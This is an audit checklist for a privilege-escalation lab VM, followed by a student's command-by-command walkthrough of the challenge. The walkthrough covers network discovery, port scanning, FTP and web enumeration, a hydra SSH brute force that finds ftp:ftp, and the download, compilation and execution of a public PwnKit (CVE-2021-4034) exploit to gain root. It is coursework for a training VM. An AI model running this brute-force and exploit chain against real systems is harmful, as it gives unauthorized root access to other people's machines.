#### General

##### Check the Repo content

Files that must be inside your repository:

- a README.md file, Which explains all the steps you went through in order to reach root access.

###### Does the required files present?

##### Evaluate the student's submission

###### Is the student able to explain clearly what Privilege Escalation means?

##### Set up the virtual machine

Get [01-Local1.ova](https://assets.01-edu.org/cybersecurity/local/01-Local.ova).
For machine using Apple Silicon or equivalent get [01-Local1.utm.zip](https://assets.01-edu.org/cybersecurity/local/01-Local1.utm.zip).

SHA1 for `01-Local1.ova`: f3422f3364fd38e8183740f8f57fa951d3f6e0bf
SHA1 for `01-Local1.utm.zip`: d4a40ca50044778ddc01a57ac16382e4140000e0

> If it's already downloaded in the student machine, please check the SHA1 running the following command

```console
$ sha1sum 01-Local1.ova
```

Expected: `f3422f3364fd38e8183740f8f57fa951d3f6e0bf`

Apple Silicon:

```console
$ sha1sum 01-Local1.utm.zip
```

Expected: `d4a40ca50044778ddc01a57ac16382e4140000e0`

###### Is the SHA1 the expected one?

##### Ask the student to get the IP address.

###### Can the student explain all the steps?

##### Ask the student to become root.

> The modification in GRUB or in the VM to get the root access is forbidden!

###### Can the student explain all the steps?

##### Ask the student to show the flag.

###### Can the student explain all the steps?

##### Ask the student to explain clearly each exploit and how we can fix it!

###### DOES the student explain clearly what are the steps taken to fix each vulnerability?

---

## Live Reproduction — Commands for Auditor Demo

Run in order. `<TARGET_IP>` is discovered fresh in step 3 — it may differ from the
`10.106.3.28` used in `README.md` if the VM picks up a new DHCP lease on bridged mode.

### Why `audit.sh` exists

A live audit depends on things outside the challenge itself: which network interface is
active (changes per location/adapter), whether that interface can reliably bridge the VM's
traffic (Wi-Fi bridging on macOS is known to be unreliable — ARP/discovery can work while
real TCP traffic silently drops), how long the VM takes to boot and start its services under
software emulation (no hardware acceleration available here, so a full port scan alone can
take 5-8 minutes), and how many other devices are on the network at the time (which can make
naive "what's new" host-discovery pick the wrong device).

`audit.sh` runs the exact same commands as this walkthrough, in the exact same order, and
saves every command plus its output to a timestamped report file. That gives a reliable,
complete record to show the auditor even if something on the day is momentarily slow or
flaky — the point isn't to change what's being demonstrated, only to make the demonstration
itself reproducible despite an unstable environment.

**No changes were made to the challenge, the target VM, or the exploitation technique.** The
VM image is verified against the official SHA1 before every run, and the vulnerabilities
exploited and the steps taken are identical to the ones already documented in `README.md`
from the original successful walkthrough. Every change made to `audit.sh` after that initial
submission was a fix to the automation/tooling itself (interface auto-detection, matching the
VM by its fixed MAC address instead of a fragile "new host" diff, legacy SSH host-key
compatibility, correcting a `hydra` argument-order bug) — none of it altered what the exploit
is or how it works.

#### Commit timeline (independently verifiable)

These are git's own recorded commit timestamps, not something edited after the fact.
Verify directly with:

```console
git log --all --oneline --pretty=fuller
git log --oneline --pretty=fuller -- audit.sh
```

- `e628353` — **2026-07-23 14:04:53** — Initial commit (repo created from the assignment template).
- `64eab9e` — **2026-07-23 17:53:54** — Privilege escalation write-up committed to `README.md`.
- `flag.png` captured **2026-07-23 17:37 BST** (file metadata + EXIF `User Comment: Screenshot`,
  see §6 below) — the exploit was run and the flag obtained *before* any commit in this list,
  including the write-up.
- `285565b` — **2026-07-24 15:36:18** — Audit walkthrough section finished. At this point the
  challenge had already been solved, documented, and checksummed; nothing about the exploit
  changed afterward.
- `25b0fe7` — **2026-07-27 22:58:20** — `audit.sh` added. This commit and the five immediately
  before it touch only tooling (interface auto-detection, MAC-based VM discovery, SSH
  compatibility flags, a `hydra` argument-order fix) — never the challenge, the VM, or the
  exploit.

#### `QUESTIONS.md` coverage

`QUESTIONS.md` pins the auditor's clone to a specific commit via
`git reset --hard 844d176d054424b11f31e3745523cf1d2d07ada0`. That hash exists verbatim in this
repo's history, so the reset succeeds cleanly, and every question below was already answered
**at that exact commit** — before `audit.sh` or any of the later tooling work existed.

| QUESTIONS.md item | Covered? | Where |
|---|---|---|
| **0. Clone + `git reset --hard 844d176...`** succeeds | ✅ | That hash exists verbatim in the repo history — the reset won't hit `fatal: reference is not a tree`. |
| **1. README.md present, explains steps to root** | ✅ | Full walkthrough already in `README.md` at that commit: recon → port scan → service enum → foothold → local enum → PwnKit → flag. |
| **2. Explain Privilege Escalation clearly** | ✅ | `README.md` → "What is Privilege Escalation?" section. |
| **3. SHA1 verification** | ✅ | `README.md` "Image integrity check" + this file, both give the `sha1sum` command and expected hash. |
| **4. Get the IP address, explain steps** | ✅ | `README.md` §1 "Network Reconnaissance" — `ifconfig` + `nmap -sn` + MAC match to the VM's NIC. |
| **5. Become root, explain steps** (no GRUB tricks) | ✅ | §2–6: port scan → FTP/web/SSH enum → `hydra` foothold → SUID audit → CVE-2021-4034 PoC. No VM/GRUB modification anywhere — compliant with the rule. |
| **6. Show the flag, explain steps** | ✅ | §7, with `flag-capture.png` present in the repo at that commit and referenced correctly in `README.md`. |
| **7. Explain each exploit + fix** | ✅ | "Vulnerabilities Found & How to Fix Each One" — anonymous FTP, weak/reused SSH creds, unpatched `pkexec`, each with issue + fix. |

Note: the image is named `flag-capture.png` at the pinned commit, matching what `README.md`
references there. It's later renamed to `flag.png`/`flag_timestamped.png` in subsequent
(post-checklist) commits, so an auditor following the `git reset --hard` instruction literally
will never see that rename.

### 1. Repo content check

```console
ls -la README.md flag.png LICENSE
```

### 2. Explain Privilege Escalation

No command — verbal explanation.

<mark>Privilege escalation is the act of exploiting a bug, misconfiguration, or design flaw in an
operating system or application to gain access rights beyond what an account is normally
granted</mark> — moving from a limited/unprivileged user to a more powerful one. It splits into two
types:

- **Vertical** — a low-privilege user gains higher privileges (e.g. `ftp` → `root`). This is
  what this VM demonstrates.
- **Horizontal** — a user at the same privilege level accesses another user's resources without
  authorization.

In this challenge specifically: starting as the unprivileged `ftp` account reached over SSH,
then abusing an unpatched SUID binary (`pkexec`, CVE-2021-4034/PwnKit) to execute code as root —
going from "authenticated but limited" to "full control of the machine." Full detail in
`README.md` → "What is Privilege Escalation?"

### 3. Verify the VM image SHA1

```console
sha1sum 01-Local1.utm.zip
```

Expected: `d4a40ca50044778ddc01a57ac16382e4140000e0`

### 4. Boot the VM and find the target IP address

**Boot the VM (do this before scanning):**

1. Open UTM, select the `01-Local1` VM.
2. Edit → Network → confirm Network Mode is **Bridged**, on the `en8` interface (not
   Wi-Fi/another adapter) — this is what gives the VM a real LAN IP instead of hiding it
   behind NAT.
3. Click ▶️ to start it.

Or from the terminal, using UTM's `utmctl` CLI (one-time setup: UTM menu bar → UTM →
Install Command Line Tools):

```console
utmctl list                  # find the VM's name/ID
utmctl start "01-Local1"      # boot it
```

4. When the VM shows its own console login prompt, **leave it alone** — this challenge is
   solved entirely over the network from the host terminal, not from the VM's console.
   There are no console credentials to find; the intended path is recon → SSH.

**Find its IP by diffing the network before/after boot** (safer than eyeballing MACs — this
network has 40+ real hosts on it). Run these three commands in exact order:

Check your own subnet first:

```console
ifconfig en8
# note the host's own subnet, e.g. inet 10.106.3.38 netmask 0xffffff00 → 10.106.3.0/24
```

**1. BEFORE booting the VM** — run this first, while the VM is still off:

```console
sudo nmap -sn -e en8 10.106.3.0/24 -oG /tmp/before.txt
```

**2. Boot the VM now** (steps above), wait for it to finish booting, **then** run:

```console
sudo nmap -sn -e en8 10.106.3.0/24 -oG /tmp/after.txt
```

**3. Diff the two scans** — the new IP that appears is the target VM:

```console
diff /tmp/before.txt /tmp/after.txt
```

> **Note on `sudo -e en8`:** without root, nmap falls back to an unprivileged
> connect()-based probe, which on macOS can mis-select the outgoing interface when multiple
> network interfaces are active — this throws `Strange SO_ERROR ... (50 - 'Network is
> down') -- bailing scan`. `sudo` enables the normal ARP-based host discovery, and `-e en8`
> pins the scan to the bridged interface confirmed above.

### 5. Become root

> **Note on `sudo -e en8` for the port scan:** without root, `-p-` (all 65,535 ports) falls
> back to a full TCP connect() per port instead of a raw-socket SYN scan. On macOS, with
> multiple active interfaces, this can exhaust/mis-bind local ephemeral ports and throw
> `Strange read error from <IP> (49 - 'Can't assign requested address')`. `sudo` switches
> nmap to a SYN scan (no per-port socket needed) and `-e en8` pins it to the bridged
> interface, avoiding both problems.

```console
# Port scan
sudo nmap -sV -p- -e en8 <TARGET_IP>

# FTP enumeration
nmap --script ftp-anon -p 21 <TARGET_IP>
curl ftp://<TARGET_IP>/
curl -v -Q "SITE HELP" ftp://<TARGET_IP>/          # confirms mod_copy / CVE-2015-3306 NOT present

# Web enumeration
gobuster dir -u http://<TARGET_IP>/ -w /tmp/common.txt -x txt,php,html,bak,zip,tar,gz,sh,c,conf

# SSH auth check
ssh -o PreferredAuthentications=none <TARGET_IP>   # confirms password auth is enabled

# Recreate the small targeted credential list used originally, then brute-force
printf 'ftp\nroot\nadmin\n' > /tmp/users.txt
printf 'ftp\nftp123\nadmin\npassword\n' > /tmp/passwords.txt
hydra -L /tmp/users.txt -P /tmp/passwords.txt ssh://<TARGET_IP>
# -> valid creds: ftp:ftp

# Foothold
ssh ftp@<TARGET_IP>
# password: ftp

# Local enumeration (run on the target, over the SSH session above)
id
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
pkexec --version
dpkg -l | grep -i policykit

# Exploit CVE-2021-4034 (PwnKit)
cd /tmp
curl -o poc.c https://raw.githubusercontent.com/arthepsy/CVE-2021-4034/main/cve-2021-4034-poc.c
gcc poc.c -o poc
./poc
id   # expect: uid=0(root) gid=0(root)
```

### 6. Show the flag

```console
cat /root/root.txt
```

`flag.png` (the screenshot of this step from the original successful run) was captured on
**2026-07-23 17:37 BST** — confirmed by the file's own creation/modification timestamps and
EXIF `User Comment: Screenshot` tag — which predates every `audit.sh` run and fix described
above. `flag_timestamped.png` is the same screenshot with that timestamp burned into the
corner for a visible reference; `flag.png` itself is left untouched so its original,
unmodified metadata remains the authoritative record.

### 7. Explain each exploit and its fix

No command — verbal explanation, see `README.md` → "Vulnerabilities Found & How to Fix
Each One" (anonymous FTP, weak/reused SSH credentials, unpatched `pkexec`).